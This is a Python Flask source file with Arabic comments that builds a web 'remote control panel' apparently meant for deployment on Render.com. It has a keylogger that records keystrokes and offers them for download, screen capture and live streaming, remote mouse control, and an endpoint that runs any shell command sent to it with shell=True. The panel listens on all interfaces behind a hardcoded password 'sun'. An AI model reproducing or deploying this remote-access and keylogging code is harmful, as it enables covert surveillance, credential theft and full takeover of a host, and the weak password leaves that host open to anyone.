# ==============================================================================
# ||    لوحة التحكم عن بعد - إصدار سحابي متوافق مع Render.com (v11)        ||
# ==============================================================================

import os
import sys
import io
import time
import threading
import numpy as np
import cv2
import socket
import subprocess  # <-- تم التأكد من وجوده

from flask import Flask, request, render_template_string, redirect, url_for, session, jsonify, send_file, Response
import pyautogui
import psutil
from PIL import Image
from pynput import keyboard
import mss

# --- إعدادات pyautogui ---
# يعمل على الخوادم السحابية ولكن بدون شاشة مرئية، لذا ستكون وظائفه محدودة
pyautogui.FAILSAFE = False
pyautogui.PAUSE = 0

# --- تعديل للبيئات السحابية (لينكس) ---
# المكتبات الخاصة بويندوز تم تعطيلها لأنها غير متوافقة
AUDIO_ENABLED = False
SCREEN_CONTROL_ENABLED = False

# --- متغيرات خاصة بمسجل ضغطات المفاتيح (Keylogger) ---
keylogger_listener = None
logged_keys = []
is_logging = threading.Event()
keylogger_lock = threading.Lock()

# --- الإعدادات الأساسية للتطبيق ---
app = Flask(__name__)
app.secret_key = os.urandom(24)
PASSWORD = "sun"  # يمكنك تغيير كلمة المرور هنا

# ==============================================================================
# ||                           وظائف التحكم بالجهاز (Backend)                   ||
# ==============================================================================

# ملاحظة: على الخادم السحابي، لن يكون هناك "جهاز" حقيقي للتحكم به.
# بعض الوظائف مثل التحكم بالماوس ولقطة الشاشة ستعمل بشكل رمزي
# ولكنها لن تعرض سطح مكتب حقيقي. ميزة "تنفيذ الأوامر" هي الأهم هنا.

def on_press(key):
    if not is_logging.is_set(): return False
    if hasattr(key, 'vk') and 96 <= key.vk <= 105:
        logged_keys.append(str(key.vk - 96)); return
    try:
        logged_keys.append(key.char)
    except AttributeError:
        special_key_map = {'space': ' ', 'enter': '\n', 'tab': '\t[TAB]\t', 'backspace': '[BACKSPACE]', 'shift': '[SHIFT]', 'shift_r': '[SHIFT]', 'ctrl': '[CTRL]', 'ctrl_r': '[CTRL]', 'alt': '[ALT]', 'alt_gr': '[ALT GR]', 'delete': '[DEL]', 'esc': '[ESC]'}
        key_name = str(key).split('.')[-1]
        logged_keys.append(special_key_map.get(key_name, f' [{key_name}] '))

def start_keylogger():
    global keylogger_listener
    with keylogger_lock:
        if keylogger_listener is None:
            logged_keys.clear(); is_logging.set()
            keylogger_listener = keyboard.Listener(on_press=on_press)
            keylogger_listener.start()
            print("Keylogger started."); return True
    return False

def stop_keylogger():
    global keylogger_listener
    with keylogger_lock:
        if keylogger_listener is not None:
            is_logging.clear(); keylogger_listener.stop(); keylogger_listener.join()
            keylogger_listener = None
            print("Keylogger stopped."); return True
    return False

# (قوالب HTML: LOGIN_TEMPLATE, CONTROL_PANEL_TEMPLATE, STREAM_TEMPLATE تبقى كما هي تماماً)
LOGIN_TEMPLATE = """
<!DOCTYPE html><html dir="rtl"><head><title>تسجيل الدخول</title><meta name="viewport" content="width=device-width, initial-scale=1.0"><style>@import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;700&display=swap'  );body{font-family:'Cairo',sans-serif;background:#f0f2f5;display:flex;justify-content:center;align-items:center;height:100vh;margin:0}.login-box{background:white;padding:40px;border-radius:12px;box-shadow:0 6px 20px rgba(0,0,0,0.08);text-align:center;width:90%;max-width:400px}h2{margin-bottom:25px;color:#333}input[type="password"]{text-align:right;width:100%;padding:12px;margin-bottom:20px;border:1px solid #ddd;border-radius:8px;box-sizing:border-box}input[type="submit"]{width:100%;padding:12px;background:#5a67d8;color:white;border:none;border-radius:8px;cursor:pointer;font-size:16px;font-weight:bold}.error{color:#e53e3e;margin-bottom:15px}</style></head><body><div class="login-box"><h2>لوحة التحكم عن بعد</h2>{% if error %}<p class="error">{{ error }}</p>{% endif %}<form method="post" action="{{ url_for('login') }}"><input type="password" name="password" placeholder="كلمة المرور" required><input type="submit" value="دخول"></form></div></body></html>
"""
CONTROL_PANEL_TEMPLATE = """
<!DOCTYPE html><html dir="rtl"><head><title>لوحة التحكم</title><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css"><style>@import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;600;700&display=swap'  );body{font-family:'Cairo',sans-serif;background-color:#f0f2f5;margin:0;padding:20px;color:#333}.header{background:linear-gradient(90deg, #5a67d8, #7f5af0);color:white;padding:20px;border-radius:12px;margin-bottom:30px;display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap}.header h1{margin:0;font-size:24px}.header .subtitle{margin:0;opacity:.9}.logout-btn{background:rgba(255,255,255,0.2);color:white;border:none;padding:10px 15px;border-radius:8px;cursor:pointer;font-family:'Cairo',sans-serif;font-weight:600}.grid-container{display:grid;grid-template-columns:repeat(auto-fit, minmax(320px, 1fr));gap:20px}.card{background:white;border-radius:12px;padding:25px;box-shadow:0 4px 15px rgba(0,0,0,0.06)}.card h3{margin-top:0;margin-bottom:20px;border-bottom:1px solid #eee;padding-bottom:10px;display:flex;align-items:center;gap:10px}.card .icon{color:#7f5af0}.button-group{display:flex;flex-wrap:wrap;gap:10px}.btn{text-decoration:none;border:none;padding:12px 20px;border-radius:8px;cursor:pointer;font-family:'Cairo',sans-serif;font-weight:600;font-size:14px;display:inline-flex;align-items:center;justify-content:center;gap:8px;transition:all .2s}.btn-primary{background-color:#5a67d8;color:white}.btn-primary:hover{background-color:#4c58b8}.btn-danger{background-color:#e53e3e;color:white}.btn-danger:hover{background-color:#c53030}.btn-warning{background-color:#dd6b20;color:white}.btn-warning:hover{background-color:#c05621}.btn-info{background-color:#3182ce;color:white}.btn-info:hover{background-color:#2b6cb0}.btn-success{background-color:#38a169;color:white}.btn-success:hover{background-color:#2f855a}#command-output{background:#2d3748;color:#f7fafc;padding:15px;border-radius:8px;margin-top:15px;min-height:100px;white-space:pre-wrap;font-family:monospace;text-align:left;direction:ltr}#download-log-btn{display:none}</style></head><body><div class="header"><div><h1><i class="fas fa-desktop icon"></i> لوحة التحكم عن بعد</h1><p class="subtitle">إدارة شاملة للنظام</p></div><form action="{{ url_for('logout') }}" method="post" style="margin:0;"><button type="submit" class="logout-btn"><i class="fas fa-sign-out-alt"></i> تسجيل الخروج</button></form></div><div class="grid-container"><div class="card"><h3><i class="fas fa-video icon"></i> البث والتحكم</h3><div class="button-group"><a href="{{ url_for('stream_page') }}" target="_blank" class="btn btn-danger"><i class="fas fa-video"></i> فتح شاشة البث</a><button onclick="sendCommand('screen_off')" class="btn btn-primary"><i class="fas fa-eye-slash"></i> إطفاء الشاشة</button><button onclick="sendCommand('screen_on')" class="btn btn-primary"><i class="fas fa-eye"></i> تشغيل الشاشة</button></div></div><div class="card"><h3><i class="fas fa-keyboard icon"></i> مسجل المفاتيح</h3><div class="button-group"><button id="log-toggle-btn" onclick="toggleKeylogger()" class="btn btn-success" data-state="stopped"><i class="fas fa-play-circle"></i><span>بدء التسجيل</span></button><a href="{{ url_for('download_log') }}" id="download-log-btn" class="btn btn-info"><i class="fas fa-download"></i> تنزيل السجل</a></div></div><div class="card"><h3><i class="fas fa-cogs icon"></i> إدارة الطاقة</h3><div class="button-group"><button onclick="sendCommand('lock')" class="btn btn-primary"><i class="fas fa-lock"></i> قفل</button><button onclick="sendCommand('signout')" class="btn btn-primary"><i class="fas fa-user-lock"></i> خروج</button><button onclick="sendCommand('restart')" class="btn btn-warning"><i class="fas fa-redo"></i> إعادة تشغيل</button><button onclick="sendCommand('shutdown')" class="btn btn-danger"><i class="fas fa-power-off"></i> إيقاف</button><button onclick="sendCommand('cancel_shutdown')" class="btn btn-info"><i class="fas fa-ban"></i> إلغاء</button></div></div><div class="card"><h3><i class="fas fa-volume-up icon"></i> التحكم في الصوت</h3><div class="button-group"><button onclick="sendCommand('mute_audio')" class="btn btn-primary"><i class="fas fa-volume-mute"></i> كتم/إلغاء</button><button onclick="sendCommand('volume_up')" class="btn btn-primary"><i class="fas fa-volume-up"></i> رفع</button><button onclick="sendCommand('volume_down')" class="btn btn-primary"><i class="fas fa-volume-down"></i> خفض</button></div></div><div class="card"><h3><i class="fas fa-terminal icon"></i> تنفيذ الأوامر</h3><div class="button-group" style="width:100%"><input type="text" id="command-input" placeholder="اكتب الأمر هنا..." style="flex-grow:1;padding:10px;border:1px solid #ddd;border-radius:8px"><button onclick="sendCommand('execute_cmd', document.getElementById('command-input').value)" class="btn btn-primary"><i class="fas fa-play"></i> تنفيذ</button></div><pre id="command-output">المخرجات تظهر هنا...</pre></div><div class="card"><h3><i class="fas fa-tools icon"></i> أدوات</h3><div class="button-group"><a href="{{ url_for('screenshot') }}" class="btn btn-primary"><i class="fas fa-camera-retro"></i> تنزيل لقطة</a><button onclick="document.getElementById('command-output').textContent = ''" class="btn btn-primary"><i class="fas fa-eraser"></i> مسح المخرجات</button></div></div></div><script>async function sendCommand(action,value=null){const response=await fetch("{{ url_for('execute_command') }}",{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({action,value})});const result=await response.json();const outputElement=document.getElementById('command-output');if(result.output){outputElement.textContent=result.output}if(result.status==='error'){alert('Error: '+result.message)}}async function toggleKeylogger(){const btn=document.getElementById('log-toggle-btn'),icon=btn.querySelector('i'),text=btn.querySelector('span'),downloadBtn=document.getElementById('download-log-btn'),currentState=btn.dataset.state;let action='stopped'===currentState?'start':'stop';const response=await fetch("{{ url_for('keylogger_control') }}",{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({action})});const result=await response.json();document.getElementById('command-output').textContent=result.message;if('success'===result.status)if('start'===action){btn.dataset.state='logging',btn.classList.remove('btn-success'),btn.classList.add('btn-danger'),icon.className='fas fa-stop-circle',text.textContent='إيقاف التسجيل',downloadBtn.style.display='none'}else btn.dataset.state='stopped',btn.classList.remove('btn-danger'),btn.classList.add('btn-success'),icon.className='fas fa-play-circle',text.textContent='بدء التسجيل',downloadBtn.style.display='inline-flex'}</script></body></html>
"""
STREAM_TEMPLATE = """
<!DOCTYPE html><html dir="rtl"><head><title>البث المباشر</title><meta name="viewport" content="width=device-width, initial-scale=1.0, user-scalable=no"><link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css"><style>@import url('https://fonts.googleapis.com/css2?family=Cairo:wght@400;600&display=swap'  );html,body{font-family:'Cairo',sans-serif;margin:0;padding:0;background-color:#1a202c;color:white;height:100%;overflow:hidden}.stream-wrapper{width:100%;height:100%;display:flex;flex-direction:column}.stream-container{flex-grow:1;display:flex;justify-content:center;align-items:center;overflow:hidden;position:relative}#stream{display:block;max-width:100%;max-height:100%;object-fit:contain;background-color:#000;}.touch-area{position:absolute;top:0;left:0;right:0;bottom:0;cursor:crosshair}.controls{background-color:rgba(0,0,0,0.5);padding:10px;display:flex;justify-content:center;align-items:center;gap:15px;flex-wrap:wrap}.btn{text-decoration:none;border:none;padding:10px 15px;border-radius:8px;cursor:pointer;font-family:'Cairo',sans-serif;font-weight:600;font-size:14px;display:inline-flex;align-items:center;justify-content:center;gap:8px;transition:all .2s}.btn-success{background-color:#38a169;color:white}.btn-danger{background-color:#e53e3e;color:white}.btn-info{background-color:#3182ce;color:white}</style></head><body><div class="stream-wrapper"><div class="stream-container" id="fullscreen-container"><img id="stream" src="{{ url_for('video_feed') }}"><div class="touch-area"></div></div><div class="controls"><button id="control-toggle" class="btn btn-danger"><i class="fas fa-mouse-pointer"></i> التحكم معطل</button><button id="fullscreen-btn" class="btn btn-info"><i class="fas fa-expand"></i> تكبير الشاشة</button></div></div><script>const touchArea=document.querySelector('.touch-area'),controlBtn=document.getElementById('control-toggle'),fullscreenBtn=document.getElementById('fullscreen-btn'),fullscreenContainer=document.getElementById('fullscreen-container');let controlEnabled=!1,lastX=0,lastY=0,lastTap=0;async function sendControlCommand(action,value){controlEnabled&&fetch("{{ url_for('execute_command') }}",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({action,value})})}controlBtn.addEventListener("click",()=>{controlEnabled=!controlEnabled,controlBtn.classList.toggle("btn-danger",!controlEnabled),controlBtn.classList.toggle("btn-success",controlEnabled),controlBtn.innerHTML=controlEnabled?'<i class="fas fa-mouse-pointer"></i> التحكم مفعل':'<i class="fas fa-mouse-pointer"></i> التحكم معطل'}),touchArea.addEventListener("touchstart",e=>{e.preventDefault(),1===e.touches.length&&(lastX=e.touches[0].clientX,lastY=e.touches[0].clientY)},{passive:!1}),touchArea.addEventListener("touchmove",e=>{e.preventDefault();if(!controlEnabled||1!==e.touches.length)return;const t=e.touches[0].clientX,n=e.touches[0].clientY,o=t-lastX,c=n-lastY;sendControlCommand("mouse_move",{dx:o,dy:c}),lastX=t,lastY=n},{passive:!1}),touchArea.addEventListener("touchend",e=>{e.preventDefault();const t=(new Date).getTime(),n=t-lastTap;n<300&&n>0?(sendControlCommand("mouse_double_click",{}),lastTap=0):(sendControlCommand("mouse_click",{}),lastTap=t)}),fullscreenBtn.addEventListener("click",()=>{document.fullscreenElement?document.exitFullscreen():fullscreenContainer.requestFullscreen().catch(e=>{alert(`خطأ في تفعيل وضع ملء الشاشة: ${e.message}`)})})</script></body></html>
"""

# ==============================================================================
# ||                       مسارات التطبيق والمنطق (Routes)                      ||
# ==============================================================================

@app.route('/', methods=['GET', 'POST'])
def login():
    if session.get('logged_in'):
        return redirect(url_for('control_panel'))
    if request.method == 'POST':
        if request.form.get('password') == PASSWORD:
            session['logged_in'] = True
            return redirect(url_for('control_panel'))
        else:
            return render_template_string(LOGIN_TEMPLATE, error='كلمة المرور غير صحيحة.')
    return render_template_string(LOGIN_TEMPLATE)

@app.route('/panel')
def control_panel():
    if not session.get('logged_in'):
        return redirect(url_for('login'))
    return render_template_string(CONTROL_PANEL_TEMPLATE)

@app.route('/screenshot')
def screenshot():
    if not session.get('logged_in'): return redirect(url_for('login'))
    img_byte_arr = io.BytesIO()
    try:
        with mss.mss() as sct:
            sct_img = sct.grab(sct.monitors[0])
            img = Image.frombytes("RGB", sct_img.size, sct_img.bgra, "raw", "BGRX")
            img.save(img_byte_arr, format='PNG')
    except mss.exception.ScreenShotError:
        # إنشاء صورة سوداء في حالة عدم وجود شاشة
        img = Image.new('RGB', (800, 600), color = 'black')
        img.save(img_byte_arr, format='PNG')
        
    img_byte_arr.seek(0)
    return send_file(img_byte_arr, mimetype='image/png', as_attachment=True, download_name=f'screenshot-{time.strftime("%Y%m%d-%H%M%S")}.png')

@app.route('/logout', methods=['POST'])
def logout():
    session.pop('logged_in', None)
    return redirect(url_for('login'))

@app.route('/stream')
def stream_page():
    if not session.get('logged_in'): return redirect(url_for('login'))
    return render_template_string(STREAM_TEMPLATE)

def generate_frames():
    while True:
        try:
            with mss.mss() as sct:
                monitor = sct.monitors[1]
                sct_img = sct.grab(monitor)
                frame = np.array(sct_img)
                # لا يمكن رسم الماوس لأنه لا يوجد ماوس حقيقي
                _, buffer = cv2.imencode('.jpg', frame, [cv2.IMWRITE_JPEG_QUALITY, 75])
                frame_bytes = buffer.tobytes()
                yield (b'--frame\r\nContent-Type: image/jpeg\r\n\r\n' + frame_bytes + b'\r\n')
                time.sleep(0.1)
        except (mss.exception.ScreenShotError, IndexError):
            # في حالة عدم وجود شاشة، بث صورة سوداء
            img = np.zeros((600, 800, 3), dtype=np.uint8)
            _, buffer = cv2.imencode('.jpg', img)
            frame_bytes = buffer.tobytes()
            yield (b'--frame\r\nContent-Type: image/jpeg\r\n\r\n' + frame_bytes + b'\r\n')
            time.sleep(1)

@app.route('/video_feed')
def video_feed():
    if not session.get('logged_in'): return "Access Denied", 401
    return Response(generate_frames(), mimetype='multipart/x-mixed-replace; boundary=frame')

@app.route('/keylogger', methods=['POST'])
def keylogger_control():
    if not session.get('logged_in'): return jsonify({'status': 'error', 'message': 'Not logged in'}), 401
    action = request.get_json().get('action')
    if action == 'start':
        return jsonify({'status': 'success', 'message': 'تم بدء تسجيل المفاتيح.'}) if start_keylogger() else jsonify({'status': 'error', 'message': 'المسجل يعمل بالفعل.'})
    elif action == 'stop':
        return jsonify({'status': 'success', 'message': 'تم إيقاف التسجيل. السجل جاهز للتنزيل.'}) if stop_keylogger() else jsonify({'status': 'error', 'message': 'المسجل لم يكن يعمل أصلاً.'})
    return jsonify({'status': 'error', 'message': 'إجراء غير معروف.'})

@app.route('/download_log')
def download_log():
    if not session.get('logged_in'): return redirect(url_for('login'))
    with keylogger_lock:
        log_content = "".join(map(str, logged_keys))
    return send_file(io.BytesIO(log_content.encode('utf-8')), mimetype='text/plain', as_attachment=True, download_name=f'keylog-{time.strftime("%Y%m%d-%H%M%S")}.txt')

@app.route('/execute', methods=['POST'])
def execute_command():
    if not session.get('logged_in'): return jsonify({'status': 'error', 'message': 'Not logged in'}), 401
    data = request.get_json()
    action, value = data.get('action'), data.get('value')
    output = ""
    try:
        # الوظائف التي لا تعمل على لينكس بدون شاشة
        if action in ['mouse_move', 'mouse_click', 'mouse_double_click']:
            output = "Mouse control is not available in this environment."
        elif action in ["shutdown", "restart", "signout", "lock", "cancel_shutdown"]:
            output = "System power actions are not available in this environment."
        elif action in ['mute_audio', 'volume_up', 'volume_down']:
            output = "Audio control is not available in this environment."
        elif action == 'screen_off' or action == 'screen_on':
            output = "Screen control is not available in this environment."
        
        # الوظيفة الأهم التي ستعمل
        elif action == 'execute_cmd' and value:
            try:
                # استخدام shell=True لتنفيذ الأوامر كنص واحد
                result = subprocess.run(value, shell=True, capture_output=True, text=True, timeout=30, encoding='utf-8', errors='ignore')
                output = result.stdout if result.stdout else result.stderr
            except subprocess.TimeoutExpired:
                output = "Error: Command timed out after 30 seconds."
            except Exception as e:
                output = f"Error executing command: {str(e)}"
        
        return jsonify({'status': 'success', 'output': output})
    except Exception as e:
        print(f"Error during execution: {e}")
        return jsonify({'status': 'error', 'message': str(e)}), 500

# ==============================================================================
# ||                نقطة بدء التشغيل (متوافقة مع Render)                      ||
# ==============================================================================
if __name__ == "__main__":
    # Render.com تقوم بتحديد المنفذ عبر متغير بيئة
    port = int(os.environ.get('PORT', 5000))
    # host="0.0.0.0" ضروري للاستماع للاتصالات الخارجية
    app.run(port=port, host="0.0.0.0", debug=False)
